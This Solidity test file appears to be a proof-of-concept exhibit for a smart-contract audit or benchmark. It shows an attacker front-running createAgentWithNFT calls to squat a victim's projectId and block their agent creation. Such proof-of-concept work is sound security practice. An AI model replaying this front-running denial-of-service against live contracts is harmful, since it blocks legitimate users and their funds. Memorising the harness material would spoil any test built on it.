// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L04b1_r3 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;
    address thirdParty;

    function exploit() internal override {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);
        thirdParty = vm.addr(0xC0FFEE);

        nft.mint(victim, 1);
        nft.mint(victim, 2);
        nft.mint(thirdParty, 3);
        nft.mint(thirdParty, 4);
        nft.mint(attacker, 100);
        nft.mint(attacker, 101);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _round(victim, keccak256("p1"), keccak256("p2"), 1, 2, 100, "createAgentWithNFT_r1");
        _round(thirdParty, keccak256("p3"), keccak256("p4"), 3, 4, 101, "createAgentWithNFT_r2");
    }

    function _round(
        address user,
        bytes32 pBefore,
        bytes32 pAfter,
        uint256 tokenBefore,
        uint256 tokenAfter,
        uint256 attackerToken,
        string memory label
    ) private {
        // Legitimate victim operation on a fresh projectId succeeds.
        vm.prank(user);
        bool okBefore = _probe(label, address(blueprint), _agentData(pBefore, "propB", "urlB", tokenBefore));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs the victim's intended projectId using the claimed
        // createAgentWithNFT entry point with the attacker's own NFT, squatting
        // the projectId and consuming the free-creation slot.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pAfter, "propA", address(0), "urlA", attackerToken);

        // Victim's fresh operation on the same projectId now reverts.
        vm.prank(user);
        bool okAfter = _probe(label, address(blueprint), _agentData(pAfter, "propA", "urlA", tokenAfter));
        assertFalse(okAfter, "after probe succeeded (no DoS)");
    }

    function _agentData(bytes32 projectId, string memory prop, string memory url, uint256 tokenId)
        private
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            prop,
            address(0),
            url,
            tokenId
        );
    }
}
